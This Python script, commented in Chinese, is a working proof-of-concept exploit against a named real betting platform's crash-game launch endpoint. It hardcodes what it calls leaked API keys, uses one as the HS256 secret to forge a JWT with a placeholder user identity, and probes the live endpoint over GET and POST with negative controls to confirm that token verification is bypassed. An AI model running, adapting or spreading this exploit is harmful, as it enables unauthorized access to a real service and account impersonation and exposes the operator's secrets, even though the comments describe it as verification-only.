#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Betika ZM crash 游戏核 gsp-crash-core-zm.betika.com /v2/game-launch
用源码泄露的旧 apiKey 作 HS256 验签密钥 -> 伪造占位身份 JWT 穿透验签层
判据：SRKa 臂 400/"unable to serve request"，随机密钥臂 401/"Invalid token. PLease log in"

前置：只需泄露密钥，无需任何账号。仅验证验签层，不下注/不充值。
"""
import base64, hashlib, hmac, json, time, sys

BASE = "https://gsp-crash-core-zm.betika.com/v2/game-launch"
ORIGIN = "https://www.betika.com"

# betika-shop 源码/环境文件中公开泄露的旧 apiKey（用于 HS256 验签，非用户口令）
LEAKED_KEY = list(b"SRKaCKCi1c5Js1ufGwvDTLvPgR5V5mp8")
# 同族另一把泄露密钥，用于证明"不是任意泄露密钥都通过"（该端点不采信）
OTHER_LEAKED_KEY = b"5eBOGiKXt7dsKwaaJcRX8owIH7BbJ8F9"
RANDOM_KEY = b"Qm9ndXNLZXlGb3JUZXN0aW5nT25seTI0"


def b64u(b: bytes) -> str:
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode()


def sign_jwt(claims: dict, key: bytes) -> str:
    header = {"alg": "HS256", "typ": "JWT"}
    signing_input = ".".join([
        b64u(json.dumps(header, separators=(",", ":")).encode()),
        b64u(json.dumps(claims, separators=(",", ":")).encode()),
    ])
    sig = hmac.new(key, signing_input.encode(), hashlib.sha256).digest()
    return signing_input + "." + b64u(sig)


def claims():
    now = int(time.time())
    return {
        "iss": "http://betika.com",
        "sub": "1",
        "profile_id": "1",
        "msisdn": "254700000000",
        "iat": now,
        "nbf": now,
        "exp": now + 3600,
        "user": {"profile_id": "1", "msisdn": "254700000000"},
    }


def probe(requests, token, label, channel="query"):
    if channel == "query":
        url = BASE + "?game_id=spribe_aviator&provider=Spribe&token=" + token
        r = requests.get(url, headers={"Origin": ORIGIN, "User-Agent": "Mozilla/5.0"}, timeout=25)
    else:
        r = requests.post(BASE, headers={"Origin": ORIGIN, "User-Agent": "Mozilla/5.0",
                                         "Content-Type": "application/json"},
                          json={"token": token}, timeout=25)
    body = r.content
    md5 = hashlib.md5(body).hexdigest()
    print(f"[{label}] {channel} -> HTTP {r.status_code} / {len(body)}B / md5 {md5} / {body[:80]!r}")
    return r.status_code, md5


def main():
    import requests
    # 1) 阳性：泄露密钥 SRKa
    tok = sign_jwt(claims(), b"".join(LEAKED_KEY))
    st_pos, md5_pos = probe(requests, tok, "SRKa(positive)")
    # 2) 阴性对照：随机密钥 / 另一把泄露密钥
    st_neg, md5_neg = probe(requests, sign_jwt(claims(), RANDOM_KEY), "random(negative)")
    st_o, md5_o = probe(requests, sign_jwt(claims(), OTHER_LEAKED_KEY), "5eBOG(negative)")
    # 3) 换信道复验
    probe(requests, tok, "SRKa(positive)", channel="body")
    probe(requests, sign_jwt(claims(), RANDOM_KEY), "random(negative)", channel="body")

    ok = (st_pos == 400 and md5_pos == "387a5e1e8b3adc422b3abd9ddd8485ed"
          and st_neg == 401 and md5_neg == "7f2f7a749112e8c5746f5bb55d685137"
          and st_o == 401)
    print("VERDICT:", "验签穿透成立" if ok else "不成立/需复核对照")
    return 0 if ok else 1


if __name__ == "__main__":
    sys.exit(main())